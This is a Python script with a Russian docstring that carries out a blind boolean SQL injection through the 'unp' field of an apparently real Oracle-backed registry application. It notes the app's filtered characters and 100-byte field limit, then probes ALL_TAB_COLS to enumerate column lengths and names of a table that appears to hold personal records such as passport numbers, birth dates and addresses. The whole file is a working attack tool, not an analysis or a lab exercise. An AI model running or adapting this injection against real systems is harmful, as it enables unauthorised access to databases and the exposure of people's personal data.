"""Кандидаты имён колонок REESTRFL_RN (F-14).

Что позволяет канал (ограничения проверены запросами):

  * идентификаторы объектов закрыты — USER_TABLES.TABLE_ID и
    USER_TAB_COLS.TABLE_ID значение не отдают;
  * приложение вырезает из значения поля `%`, `;`, `|`, `&`, `<`, `>`,
    поэтому остаются только сравнения через `=`;
  * лимит значения поля — 100 Б (проверено: 100 Б проходит, 101 Б отбрасывается),
    обёртка внедрения "'OR " + условие + "--" съедает 6 Б, условие укладывается
    в 94 символа.

Форма, которая влезает и не требует хвоста:

    EXISTS(SELECT 1 FROM ALL_TAB_COLS
           WHERE TABLE_NAME='REESTRFL_RN' AND COLUMN_NAME='UNP')

EXISTS — булево условие, поэтому на два предиката хватает места, и по той же
причине варианты с INSTR() не помещаются: там нужен хвост "=1".

Ход работы: длина имён (по одной колонке на длину), затем словарь имён.

    python3 column_candidates.py [имя таблицы]
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, decode, request  # noqa: E402

LIMIT = 100
WRAPPER = 6
OUT = '/vercel/share/v0-project/data/grp/column_candidates.json'

STEMS = [
    'UNP', 'FULL_NAME', 'STATE', 'PASP', 'IDENT', 'IDENTNO', 'IDNO', 'ID',
    'UID', 'GUID', 'DOC', 'DOCNO', 'DOCUMENT', 'PASSPORT', 'PASS',
    'BIRTH', 'BIRTHDATE', 'DOB', 'SEX', 'GENDER', 'SEXCODE', 'MALE', 'FEMALE',
    'ADDR', 'ADDRESS', 'REG', 'REGDATE', 'REGISTRATION', 'TYPE', 'KIND',
    'STATUS', 'ACTIVE', 'FLAG', 'CODE', 'NUM', 'NUMBER', 'PERSON', 'PERSONAL',
    'SUBJ', 'SUBJECT', 'CITIZEN', 'NATIONAL', 'NATIONALITY', 'OKPO', 'INN',
    'SNILS', 'DECL', 'DECLAR', 'GROUP', 'GRP', 'ORDER', 'SERIAL', 'ISSUE',
    'WORK', 'JOB', 'POSITION', 'PHONE', 'EMAIL', 'YEAR', 'PLACE', 'CITY',
    'REGION', 'DISTRICT', 'LIVING', 'PRIZNAK', 'DATAREG', 'DATEOFBIRTH',
    'BIRTHPLACE', 'TYPEPERSON', 'KINDPERSON', 'PASPID', 'PERSONID',
    'PERSONNO', 'CITIZENID', 'FL', 'FIO', 'IO', 'ADR', 'IDNUM', 'NUMDOC',
    'DOCNUM', 'NUMID', 'IDNUMB', 'IDENTNUM', 'IDNO2',
]
SUFFIXES = ['', '_NO', '_NUM', '_NUMBER', 'NO', 'NUM', 'NUMBER', '_ID', 'ID',
            '_CODE', 'CODE', '_DATE', 'DATE', '_TYPE', 'TYPE', '_AT', '_TIME',
            'N', 'R']


def probe(cond):
    """Один бит: истинно ли условие. Превышение лимита — исключение."""
    value = "'OR " + cond + "--"
    if len(value) > LIMIT:
        raise ValueError('значение поля %d Б > %d Б' % (len(value), LIMIT))
    frame = build_frame_v(ident='', fio='Тест', unp=value, mode=10, doctype=12)
    st, data, el = request(frame)
    return '//OK[' in decode(data)


def exists_column(table, name):
    cond = ("EXISTS(SELECT 1 FROM ALL_TAB_COLS WHERE TABLE_NAME='%s' "
            "AND COLUMN_NAME='%s')" % (table, name))
    if len(cond) + WRAPPER > LIMIT:
        return None
    return probe(cond)


def has_length(table, length):
    cond = ("EXISTS(SELECT 1 FROM ALL_TAB_COLS WHERE TABLE_NAME='%s' "
            "AND LENGTH(COLUMN_NAME)=%d)" % (table, length))
    if len(cond) + WRAPPER > LIMIT:
        return None
    return probe(cond)


def main():
    table = sys.argv[1] if len(sys.argv) > 1 else 'REESTRFL_RN'
    check = ("EXISTS(SELECT 1 FROM ALL_TAB_COLS WHERE TABLE_NAME='%s' "
             "AND COLUMN_NAME='UNP')" % table)
    print('контроль на известной колонке UNP: %s' % ('да' if probe(check) else 'нет'))

    lengths = []
    for n in range(1, 13):
        if has_length(table, n):
            lengths.append(n)
    print('длины имён колонок:', lengths)

    names = []
    for stem in STEMS:
        for suffix in SUFFIXES:
            name = stem + suffix
            if name not in names:
                names.append(name)
    print('кандидатов к проверке: %d' % len(names))

    confirmed = []
    with ThreadPoolExecutor(max_workers=8) as pool:
        results = list(pool.map(lambda name: (name, exists_column(table, name)), names))
    for name, hit in results:
        if hit:
            confirmed.append(name)
    print('подтверждённые имена (%d):' % len(confirmed), confirmed)

    with open(OUT, 'w') as fh:
        json.dump({'table': table, 'checked': len(names),
                   'lengths': lengths, 'confirmed': confirmed},
                  fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % OUT)


if __name__ == '__main__':
    main()
